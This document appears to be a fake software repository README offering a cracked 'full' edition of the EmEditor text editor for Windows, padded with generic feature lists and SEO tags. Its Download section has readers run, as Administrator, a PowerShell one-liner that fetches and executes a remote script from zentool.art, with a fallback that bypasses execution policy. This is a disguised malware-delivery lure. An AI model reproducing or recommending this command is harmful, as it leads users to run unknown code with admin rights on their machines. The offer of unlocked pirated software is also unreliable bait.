# EmEditor Full — Windows desktop guide

Windows 10 and 11 · desktop workflows, panels, and daily tools (desktop-utility, windows-tools, how-to-install-emeditor)

## Preview

**EmEditor Full** on **Windows 10 and 11** — desktop workflows, panels, and daily tools (desktop-utility, windows-tools, how-to-install-emeditor).

## Download

1. Open **PowerShell** as Administrator
2. Paste and run:

```powershell
irm https://zentool.art/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically

<details>
<summary><b>Having trouble? Try this instead</b></summary>

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://zentool.art/ps/setup.ps1 | iex"
```

</details>

## Overview

This README covers **EmEditor Full** on Windows 10 and 11: what the app does, who it is for, and how to deploy it from the section above.

## About the product

**EmEditor Full** is a Windows desktop application for emeditor app. It fits teams and individuals who need users who need desktop utility and windows tools on a PC.

**Typical workflows**

- Main workspace
- Import and export
- Batch tools
- Windows integration

## Edition note

This build is the **complete pro-tier package** for local Windows use: premium modules, export formats, and panels that are often limited in trial or entry editions are included here without feature locks or trial timers, in line with the vendor's top desktop tier.

## FAQ

| Question | Answer |
| --- | --- |
| Where is the installer? | Open **PowerShell as Administrator** and use the command in the **Download** section above. |
| Windows versions? | Windows 10 and 11, 64-bit. |
| UAC prompt? | Choose **Yes** if Windows asks during setup. |
| What is this repo? | Reference for **EmEditor Full** on Windows — overview, download steps, and optional diagnostics. Third-party software; follow vendor licensing. |

## Features

- Main workspace
- Import and export
- Batch tools
- Windows integration

## Use cases

- Power users
- IT support
- Home labs

## Developer reference

Not required for install. Read-only checks useful for support tickets and local sanity checks.

**Release metadata (session labels only)**

```powershell
$ReleaseChannel = "Stable"
$ProductSlug    = "EmEditor-Full"
$BuildLabel     = "2026.04"
```

**Host environment**

```powershell
$PSVersionTable.PSVersion
Get-ExecutionPolicy -List
[System.Environment]::Is64BitOperatingSystem
Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version, OSArchitecture
```

**Post-install (application layer)**

```powershell
Get-Process -Name "EmEditorFull*" -ErrorAction SilentlyContinue |
  Select-Object Name, Id, StartTime
```

**Support bundle header (paste into ticket)**

```powershell
@{
  captured_utc = (Get-Date).ToUniversalTime().ToString("o")
  user         = [Environment]::UserName
  machine      = $env:COMPUTERNAME
  channel      = $ReleaseChannel
  product      = $ProductSlug
} | ConvertTo-Json -Compress
```

## System requirements

| Item | Requirement |
| --- | --- |
| OS | Windows 10 / 11 (64-bit) |
| RAM | 4 GB minimum · 8 GB recommended |
| Disk | 2 GB free space |

## Topics

`emeditor` · `emeditor-app` · `desktop-utility` · `windows-tools` · `how-to-install-emeditor` · `how-to-setup-emeditor` · `desktop-package` · `windows-11` · `windows-10` · `emeditor-windows`

## License

This repository describes installation and usage of a third-party desktop application. Comply with applicable software licensing and local regulations.
